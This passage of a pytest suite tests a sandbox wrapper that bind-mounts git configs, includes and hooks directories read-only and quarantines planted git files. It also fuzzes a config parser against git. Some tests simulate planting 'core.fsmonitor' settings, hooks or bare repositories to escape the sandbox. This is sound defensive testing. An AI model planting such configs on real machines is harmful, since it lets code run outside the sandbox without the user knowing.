    _home(tmp_path, monkeypatch)
    mono = tmp_path / "mono"
    proj = _project(mono / "frontend").resolve()
    _repo_with_config(mono).write_text("[include]\n\tpath = ../frontend/local.gitconfig\n"
                                       "[core]\n\thooksPath = frontend/.husky/_\n")
    (proj / "local.gitconfig").write_text("[user]\n\tname = x\n")
    (proj / ".husky" / "_").mkdir(parents=True)
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for p in (proj / "local.gitconfig", proj / ".husky" / "_"):
        assert _index(cmd, "--ro-bind", p) > bound, p


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_git_directorys_commondir_is_followed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                argv: list[str]) -> None:
    """A .git directory with a commondir file (and that file itself) is followed like a worktree's:
    the common directory's config, and what it includes, are read by git too."""
    _home(tmp_path, monkeypatch)
    main = tmp_path / "main"
    _repo_with_config(main)
    proj = _project(tmp_path / "proj").resolve()
    (main / ".git" / "config").write_text(f"[include]\n\tpath = {proj}/shared.gitconfig\n")
    (proj / "shared.gitconfig").write_text("[user]\n\tname = x\n")
    _git(proj)
    (proj / "commondir.txt").write_text(f"{main / '.git'}\n")
    (proj / ".git" / "commondir").symlink_to("../commondir.txt")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for p in (proj / "commondir.txt", proj / "shared.gitconfig"):
        assert _index(cmd, "--ro-bind", p) > bound, p


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_the_global_configs_hooks_path_is_read_only(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                    argv: list[str]) -> None:
    """core.hooksPath = .githooks in ~/.gitconfig makes git run hooks from each repository's
    .githooks."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)
    (proj / ".githooks").mkdir()
    (Path(os.environ["HOME"]) / ".gitconfig").write_text("[core]\n\thooksPath = .githooks\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".githooks") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_an_include_reached_through_two_names_is_followed_under_each(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """a/config and b/config link to one file including child.config: git reads a/child.config
    and b/child.config, since a relative include resolves from the name it opened."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[include]\n\tpath = ../a/config\n\tpath = ../b/config\n")
    (proj / "shared.gitconfig").write_text("[include]\n\tpath = child.config\n")
    for d in ("a", "b"):
        (proj / d).mkdir()
        (proj / d / "config").symlink_to("../shared.gitconfig")
        (proj / d / "child.config").write_text("[user]\n\tname = x\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for d in ("a", "b"):
        assert _index(cmd, "--ro-bind", proj / d / "child.config") > bound, d


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_every_planted_include_is_moved_aside(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                              argv: list[str]) -> None:
    """More changed places than the link limit: each one is moved aside."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    names = [f"inc{i}.gitconfig" for i in range(45)]
    _repo_with_config(proj).write_text("[include]\n" + "".join(f"\tpath = ../{n}\n" for n in names))

    def plant() -> None:
        for n in names:
            (proj / n).write_text("[core]\n\tfsmonitor = x\n")

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=plant)
    assert rc == 1
    assert [n for n in names if (proj / n).exists()] == []


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_directory_above_replaced_by_a_link_moves_nothing(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                            argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    outer = tmp_path / "outer"
    proj = _project(outer / "proj").resolve()
    other = tmp_path / "other"
    _bare(_project(other / "proj"))

    def replace() -> None:
        outer.rename(tmp_path / "outer.old")
        outer.symlink_to(other)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=replace)
    assert rc == 1
    assert (other / "proj" / "HEAD").is_file()
    assert not list(other.rglob("*.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_an_unparseable_config_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text('[core]\n\thooksPath = "unterminated\n')
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 1
    assert cmd == []


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("what", ["config-directory", "include-directory", "include-fifo"])
def test_a_config_that_is_not_a_regular_file_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                        argv: list[str], what: str) -> None:
    """git refuses a directory where it reads a config (.git/config, an include), and blocks on a
    FIFO, so neither is passed over."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    config = _repo_with_config(proj)
    if what == "config-directory":
        config.unlink()
        config.mkdir()
    else:
        config.write_text("[include]\n\tpath = ../inc\n")
        if what == "include-directory":
            (proj / "inc").mkdir()
        else:
            os.mkfifo(proj / "inc")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 1
    assert cmd == []


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_git_config_system_is_normalized_as_git_normalizes_it(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """git resolves ".." in GIT_CONFIG_SYSTEM as text, so <proj>/alias/../system-config names
    <proj>/system-config even with alias a link elsewhere."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)
    (proj / "system-config").write_text("[user]\n\tname = x\n")
    elsewhere = tmp_path / "elsewhere" / "deep"
    elsewhere.mkdir(parents=True)
    (proj / "alias").symlink_to(elsewhere)
    monkeypatch.setenv("GIT_CONFIG_SYSTEM", f"{proj}/alias/../system-config")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "system-config") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("default", [".gitconfig", "xdg"])
def test_the_default_global_configs_are_followed_beside_an_override(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str], default: str) -> None:
    """With GIT_CONFIG_GLOBAL (or XDG_CONFIG_HOME) set, git skips ~/.gitconfig (or
    ~/.config/git/config), but a git run without it reads them: their hooksPath is followed."""
    _home(tmp_path, monkeypatch)
    home = tmp_path / "home"
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)
    (proj / ".hooks").mkdir()
    if default == ".gitconfig":
        monkeypatch.setenv("GIT_CONFIG_GLOBAL", os.devnull)
        config = home / ".gitconfig"
    else:
        monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "elsewhere"))
        config = home / ".config" / "git" / "config"
        config.parent.mkdir(parents=True)
    config.write_text("[core]\n\thooksPath = .hooks\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".hooks") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("where", ["global", "include"])
def test_the_null_device_is_an_empty_config(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                            argv: list[str], where: str) -> None:
    """GIT_CONFIG_GLOBAL=/dev/null (or an include of it) is how git is told to read no config."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    config = _repo_with_config(proj)
    if where == "global":
        monkeypatch.setenv("GIT_CONFIG_GLOBAL", os.devnull)
    else:
        config.write_text(f"[include]\n\tpath = {os.devnull}\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".git") > _index(cmd, "--bind", proj)


# git's own parser is the oracle for parse_config(): every variable, or that git refuses the file.

_CONFIG_CASES = [
    "[core]\n\thooksPath = .husky/_\n",
    "[core] hooksPath = x\n",
    "[Core]\n\tHooksPath=x",
    "[include]\npath = a\npath = \"b c\"\n",
    '[includeIf "gitdir:~/work/"]\n\tpath = w.cfg\n',
    '[includeIf "Gitdir/i:X\\"y\\\\z"]\n\tpath = w.cfg\n',
    "[includeIf.foo]\npath = legacy\n",
    "[core.Sub]\nhooksPath = legacy\n",
    "[core]\n\thooksPath = a\\\n b\n",
    "[core]\n\thooksPath = a # comment\n",
    "[core]\n\thooksPath = a ; comment\n",
    '[core]\n\thooksPath = "a # not" b  \n',
    "[core]\n\thooksPath = a\\tb\\nc\\bd\\\\e\\\"f\n",
    "[core]\n\thooksPath = a\\qb\n",
    "[core]\n\thooksPath = \"open\n",
    "[core]\n\tbare\n",
    "[core]\n\tbare # c\n",
    "[core]\n\t1bad = x\n",
    "[co re]\nx = y\n",
    "[core \"sub\" ]\nx = y\n",
    "[core  \"sub\"]\nx = y\n",
    "[core\t\"a\\b\"]\nx = y\n",
    "[]\nx = y\n",
    "[core]\r\n\thooksPath = crlf\r\n",
    "\ufeff[core]\nhooksPath = bom\n",
    "# only a comment\n; another\n",
    "[core]\n\thooksPath =    \n",
    "[core]\n\thooksPath = a\tb   c\t\n",
    "[core]\n\thooksPath = a\rb\n",
    "[core]\n\thooksPath = a\vb\n",
    "[a]\nb = 1\n[c \"D\"]\ne-f = 2\n",
    "[core]\nx=\"\"\n",
    "[core]\nx = \\\n",
    "[core]\nx",
    "[core",
    "[core \"x",
]


def _git_list(text: str, tmp: Path) -> list[tuple[str, str | None]] | None:
    f = tmp / "c"
    f.write_bytes(text.encode("utf-8"))
    env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
    proc = subprocess.run(["git", "config", "--file", str(f), "--no-includes", "-z", "--list"],
                          capture_output=True, env=env, check=False)
    if proc.returncode != 0:
        return None
    out: list[tuple[str, str | None]] = []
    for record in proc.stdout.decode("utf-8", "surrogateescape").split("\0")[:-1]:
        key, sep, value = record.partition("\n")
        out.append((key, value if sep else None))
    return out


def _parse(text: str) -> list[tuple[str, str | None]] | None:
    try:
        return cwd_repository.parse_config(text)
    except cwd_repository.ConfigSyntaxError:
        return None


def _fuzz_cases(n: int) -> list[str]:
    rng = random.Random(131)
    pieces = ["[", "]", '"', "\\", "=", "#", ";", " ", "\t", "\n", "\r", "a", "B", ".", "-", "1",
              "core", "hooksPath", "include", "path", "\\n", "\\t", "\\\n", '"x"']
    cases = []
    for _ in range(n):
        head = rng.choice(["[core]\n", '[includeIf "c"]\n', "[a.B]\n", ""])
        cases.append(head + "".join(rng.choice(pieces) for _ in range(rng.randint(1, 25))))
    return cases


def _value_cases(n: int) -> list[str]:
    """Mostly valid values, for parse_value(): quoting, escapes, comments and whitespace."""
    rng = random.Random(1310)
    pieces = ["a", "b/c", " ", "  ", "\t", "\n", "\\\\", '\\"', '"', "#", ";", "\\\n", "\r", "~", ".", "\t "]
    pieces = [x.encode().decode("unicode_escape") for x in pieces]
    cases = []
    for _ in range(n):
        key = rng.choice(["[core]\n\thooksPath", "[include]\npath", '[includeIf "gitdir:x"]\n path'])
        val = "".join(rng.choice(pieces) for _ in range(rng.randint(0, 12)))
        cases.append(f"{key} ={val}\n[user]\nname = n\n")
    return cases


@pytest.mark.skipif(shutil.which("git") is None, reason="needs git as the oracle")
@pytest.mark.parametrize("text", _CONFIG_CASES + _fuzz_cases(400) + _value_cases(400))
def test_parse_config_matches_git(tmp_path: Path, text: str) -> None:
    want = _git_list(text, tmp_path)
    if want is not None and any("." not in key for key, _ in want):
        pytest.skip("a variable outside any section")
    assert _parse(text) == want


def test_references_are_what_git_follows() -> None:
    variables = cwd_repository.parse_config(
        "[include]\npath = a\n[includeIf \"gitdir:x\"]\npath = b\n[includeIf.c]\npath = c\n"
        "[core]\nhooksPath = h\n[core \"x\"]\nhooksPath = no\n[include \"x\"]\npath = no\n"
        "[include]\npath\n")
    assert cwd_repository._references(variables) == [
        ("include.path", "a"), ("includeif.gitdir:x.path", "b"), ("includeif.c.path", "c"),
        ("core.hookspath", "h")]


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("which", ["config", "hook"])
def test_a_hard_linked_config_or_hook_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                 argv: list[str], which: str) -> None:
    """A hard link elsewhere in the working directory is another name for the same file, which
    the read-only bind of .git does not cover."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    config = _repo_with_config(proj)
    if which == "config":
        os.link(config, proj / "repo-config")
    else:
        (proj / "pre-commit").write_text("#!/bin/sh\n")
        os.link(proj / "pre-commit", proj / ".git" / "hooks" / "pre-commit")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 1
    assert cmd == []


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_bare_repository_planted_in_a_directory_above_is_reported(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """From ~/.npm/project with ~/.npm writable, git would find a bare repository planted in
    ~/.npm; it lies outside the working directory, so it is reported, not moved."""
    _home(tmp_path, monkeypatch)
    npm = tmp_path / "npm"
    proj = _project(npm / "project").resolve()
    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=lambda: _bare(npm))
    assert rc == 1
    assert (npm / "HEAD").is_file()


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_hooks_path_follows_core_worktree(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """core.worktree = ../tree (relative to the git directory) moves the top of the working tree,
    which a relative core.hooksPath is resolved against."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "repo").resolve()
    _repo_with_config(proj).write_text("[core]\n\tworktree = ../tree\n\thooksPath = .hooks\n")
    (proj / "tree" / ".hooks").mkdir(parents=True)
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "tree" / ".hooks") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_config_that_cannot_be_traced_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                   argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[include]\n\tpath = ../locked/extra.gitconfig\n")
    (proj / "locked").mkdir()
    (proj / "locked" / "extra.gitconfig").write_text("[user]\n\tname = x\n")
    (proj / "locked").chmod(0)
    try:
        rc, cmd = _run(monkeypatch, argv, cwd=proj)
    finally:
        (proj / "locked").chmod(0o755)
    assert rc == 1
    assert cmd == []


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_an_empty_git_directory_does_not_stop_the_search(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                         argv: list[str]) -> None:
    """git passes over a .git that is not a git directory and uses the repository above."""
    _home(tmp_path, monkeypatch)
    mono = tmp_path / "mono"
    proj = _project(mono / "frontend").resolve()
    _repo_with_config(mono).write_text("[include]\n\tpath = ../frontend/local.gitconfig\n")
    (proj / "local.gitconfig").write_text("[user]\n\tname = x\n")
    (proj / ".git").mkdir()
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "local.gitconfig") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_planted_git_file_naming_an_invalid_path_is_moved_aside(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=lambda: (proj / ".git").write_text("gitdir: \0x\n"))
    assert rc == 1
    assert not (proj / ".git").exists()
    assert list(proj.glob(".git.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_carriage_return_in_a_config_value_is_kept(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                     argv: list[str]) -> None:
    """git reads a lone carriage return as part of a value: hooksPath = hooks<CR>alt."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_bytes(b"[core]\n\thooksPath = hooks\ralt\n")
    (proj / "hooks\ralt").mkdir()
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "hooks\ralt") > _index(cmd, "--bind", proj)


def test_looks_like_git_dir_follows_git(tmp_path: Path) -> None:
    """git's is_git_directory(): a valid HEAD (validate_headref()) and searchable objects (in the
    common directory, with a commondir) and refs."""
    def repo(name: str, head: str | None = "ref: refs/heads/main\n") -> Path:
        d = tmp_path / name
        (d / "objects").mkdir(parents=True)
        (d / "refs").mkdir()
        if head is not None:
            (d / "HEAD").write_text(head)
        return d

    looks = cwd_repository.looks_like_git_dir
    assert looks(repo("symbolic"))
    assert looks(repo("spaced", "ref:\t refs/heads/x"))
    assert looks(repo("detached", "0123456789abcdefABCDEF0123456789abcdef01\n"))
    assert looks(repo("sha256", "a" * 64))
    assert not looks(repo("garbage", "nonsense\n"))
    assert not looks(repo("short-oid", "0123456789abcdef\n"))
    assert not looks(repo("not-refs", "ref: heads/main\n"))
    assert not looks(repo("no-head", None))
    linked = repo("linked", None)
    (linked / "HEAD").symlink_to("refs/heads/main")
    assert looks(linked)
    elsewhere = repo("link-elsewhere", None)
    (elsewhere / "HEAD").symlink_to("../other")
    assert not looks(elsewhere)
    head_dir = repo("head-dir", None)
    (head_dir / "HEAD").mkdir()
    assert not looks(head_dir)
    objects_file = repo("objects-file")
    (objects_file / "objects").rmdir()
    (objects_file / "objects").write_text("")
    assert not looks(objects_file)
    common = repo("common")
    worktree = tmp_path / "wt"
    (worktree / "refs").mkdir(parents=True)
    (worktree / "HEAD").write_text("ref: refs/heads/wt\n")
    (worktree / "commondir").write_text("../common\n")
    assert looks(worktree)
    (common / "objects").rmdir()
    assert not looks(worktree), "objects is looked for in the common directory"
    fifo = repo("fifo", None)
    os.mkfifo(fifo / "HEAD")
    with pytest.raises(OSError):
        looks(fifo)


def test_looks_like_git_dir_checks_refs_and_objects_where_git_does(tmp_path: Path,
                                                                   monkeypatch: pytest.MonkeyPatch) -> None:
    """is_git_directory() looks for refs in the common directory, not the worktree's git
    directory, and for GIT_OBJECT_DIRECTORY (relative to the working directory) in place of
    objects; GIT_COMMON_DIR replaces commondir."""
    for name in ("GIT_COMMON_DIR", "GIT_OBJECT_DIRECTORY"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.chdir(tmp_path)
    looks = cwd_repository.looks_like_git_dir
    common = tmp_path / "common"
    (common / "objects").mkdir(parents=True)
    (common / "refs").mkdir()
    wt = tmp_path / "wt"
    wt.mkdir()
    (wt / "HEAD").write_text("ref: refs/heads/wt\n")
    (wt / "commondir").write_text("../common\n")
    assert looks(wt), "refs only in the common directory"
    (common / "refs").rmdir()
    (wt / "refs").mkdir()
    assert not looks(wt), "the worktree's own refs do not count"
    (common / "refs").mkdir()
    (common / "objects").rmdir()
    assert not looks(wt)
    (tmp_path / "objs").mkdir()
    monkeypatch.setenv("GIT_OBJECT_DIRECTORY", "objs")
    assert looks(wt), "GIT_OBJECT_DIRECTORY replaces objects"
    monkeypatch.setenv("GIT_OBJECT_DIRECTORY", "missing")
    (common / "objects").mkdir()
    assert not looks(wt), "even when objects exists"
    monkeypatch.delenv("GIT_OBJECT_DIRECTORY")
    other = tmp_path / "other"
    (other / "objects").mkdir(parents=True)
    plain = tmp_path / "plain"
    plain.mkdir()
    (plain / "HEAD").write_text("ref: refs/heads/main\n")
    monkeypatch.setenv("GIT_COMMON_DIR", "other")
    assert not looks(plain)
    (other / "refs").mkdir()
    assert looks(plain), "GIT_COMMON_DIR is the common directory"


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("layout", ["common-refs", "object-directory"])
def test_a_git_directory_git_accepts_is_followed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                 argv: list[str], layout: str) -> None:
    """A .git whose refs are only in its common directory, or whose objects GIT_OBJECT_DIRECTORY
    supplies, is a git directory to git: what its config includes is read-only."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    git = proj / ".git"
    git.mkdir()
    (git / "HEAD").write_text("ref: refs/heads/main\n")
    (git / "config").write_text("[include]\n\tpath = ../local.gitconfig\n")
    (proj / "local.gitconfig").write_text("[user]\n\tname = x\n")
    if layout == "common-refs":
        main = tmp_path / "main"
        (main / "objects").mkdir(parents=True)
        (main / "refs").mkdir()
        (git / "commondir").write_text(f"{main}\n")
        (git / "objects").mkdir()
    else:
        (git / "refs").mkdir()
        (tmp_path / "objects").mkdir()
        monkeypatch.setenv("GIT_OBJECT_DIRECTORY", str(tmp_path / "objects"))
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "local.gitconfig") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_relative_xdg_config_home_is_relative_to_the_working_directory(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """git reads $XDG_CONFIG_HOME/git/config as written: a relative one from the working
    directory."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)
    (proj / "settings" / "git").mkdir(parents=True)
    (proj / "settings" / "git" / "config").write_text("[core]\n\thooksPath = .hk\n")
    (proj / ".hk").mkdir()
    monkeypatch.setenv("XDG_CONFIG_HOME", "settings")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for p in (proj / "settings" / "git" / "config", proj / ".hk"):
        assert _index(cmd, "--ro-bind", p) > bound, p


@pytest.mark.skipif(os.geteuid() == 0, reason="root reads an unreadable file")
@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_git_directory_with_an_unreadable_head_does_not_stop_the_search(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """validate_headref() fails on a HEAD git cannot open, so git searches on to the monorepo's
    repository."""
    _home(tmp_path, monkeypatch)
    mono = tmp_path / "mono"
    proj = _project(mono / "frontend").resolve()
    _repo_with_config(mono).write_text("[include]\n\tpath = ../frontend/local.gitconfig\n")
    (proj / "local.gitconfig").write_text("[user]\n\tname = x\n")
    _git(proj)
    head = proj / ".git" / "HEAD"
    head.chmod(0)
    try:
        assert not cwd_repository.looks_like_git_dir(proj / ".git")
        rc, cmd = _run(monkeypatch, argv, cwd=proj)
    finally:
        head.chmod(0o644)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "local.gitconfig") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_git_directory_with_an_invalid_head_does_not_stop_the_search(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    mono = tmp_path / "mono"
    proj = _project(mono / "frontend").resolve()
    _repo_with_config(mono).write_text("[include]\n\tpath = ../frontend/local.gitconfig\n")
    (proj / "local.gitconfig").write_text("[user]\n\tname = x\n")
    _git(proj)
    (proj / ".git" / "HEAD").write_text("garbage\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "local.gitconfig") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_gitdir_and_commondir_are_taken_literally(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                  argv: list[str]) -> None:
    """git does not expand ~ in a .git file's gitdir: or in commondir: ~/wt is a directory
    named ~ under the .git file's directory."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    tilde = proj / "~"
    _bare(tilde / "common")
    (tilde / "common" / "config").write_text("[user]\n\tname = x\n")
    (tilde / "wt" / "refs").mkdir(parents=True)
    (tilde / "wt" / "HEAD").write_text("ref: refs/heads/wt\n")
    (tilde / "wt" / "commondir").write_text("~/../../common\n")
    (tilde / "wt" / "~").mkdir()
    (tilde / "wt" / "config").write_text("[user]\n\tname = y\n")
    (proj / ".git").write_text("gitdir: ~/wt\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for p in (tilde / "wt" / "config", tilde / "common" / "config"):
        assert _index(cmd, "--ro-bind", p) > bound, p


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_a_planted_commondir_with_a_nul_byte_is_still_handled(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                               argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)

    def plant() -> None:
        (proj / "HEAD").write_text("ref: refs/heads/main\n")
        (proj / "commondir").write_text("\0x\n")

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=plant)
    assert rc == 1
    assert not (proj / "HEAD").exists()
    assert list(proj.glob("HEAD.pa-quarantine-*"))


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_prefix_interpolation_is_followed_under_each_possible_prefix(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """include.path = %(prefix)/... is under git's installation prefix: that of each git on PATH
    (found by its path; nothing is run) is followed."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[include]\n\tpath = %(prefix)/etc/extra.gitconfig\n")
    marker = tmp_path / "git-ran"
    tool = proj / "tool"
    (tool / "bin").mkdir(parents=True)
    (tool / "bin" / "git").write_text(f"#!/bin/sh\ntouch {marker}\n")
    (tool / "bin" / "git").chmod(0o755)
    (tool / "etc").mkdir()
    (tool / "etc" / "extra.gitconfig").write_text("[user]\n\tname = x\n")
    monkeypatch.setenv("PATH", f"{tool / 'bin'}{os.pathsep}{os.environ['PATH']}")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", tool / "etc" / "extra.gitconfig") > _index(cmd, "--bind", proj)
    assert not marker.exists()


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_prefix_interpolation_of_an_absolute_path_is_that_path(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """git's system_path() keeps an absolute remainder as it is: %(prefix)//abs/x.gitconfig is
    /abs/x.gitconfig, under no prefix."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text(f"[include]\n\tpath = %(prefix)/{proj / 'extra.gitconfig'}\n")
    (proj / "extra.gitconfig").write_text("[user]\n\tname = x\n")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "extra.gitconfig") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_git_dir_in_the_environment_is_followed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                argv: list[str]) -> None:
    """GIT_DIR=metadata makes git use that git directory instead of searching."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    meta = _bare(proj / "metadata")
    (meta / "config").write_text("[include]\n\tpath = ../inc.gitconfig\n")
    (proj / "inc.gitconfig").write_text("[user]\n\tname = x\n")
    monkeypatch.setenv("GIT_DIR", "metadata")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for p in (meta, proj / "inc.gitconfig"):
        assert _index(cmd, "--ro-bind", p) > bound, p


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_hooks_path_with_git_dir_is_relative_to_the_working_directory(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str]) -> None:
    """With GIT_DIR and no work tree set, the working directory is the top of the working tree,
    even inside another repository, so a relative core.hooksPath is taken from there."""
    _home(tmp_path, monkeypatch)
    mono = (tmp_path / "mono").resolve()
    _git(mono)
    proj = _project(mono / "frontend")
    meta = _bare(proj / "metadata")
    (meta / "config").write_text("[core]\n\thooksPath = .hooks\n")
    (proj / ".hooks").mkdir()
    monkeypatch.setenv("GIT_DIR", "metadata")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".hooks") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("variable", ["GIT_OBJECT_DIRECTORY", "GIT_COMMON_DIR"])
def test_discovery_is_also_followed_without_the_environments_overrides(
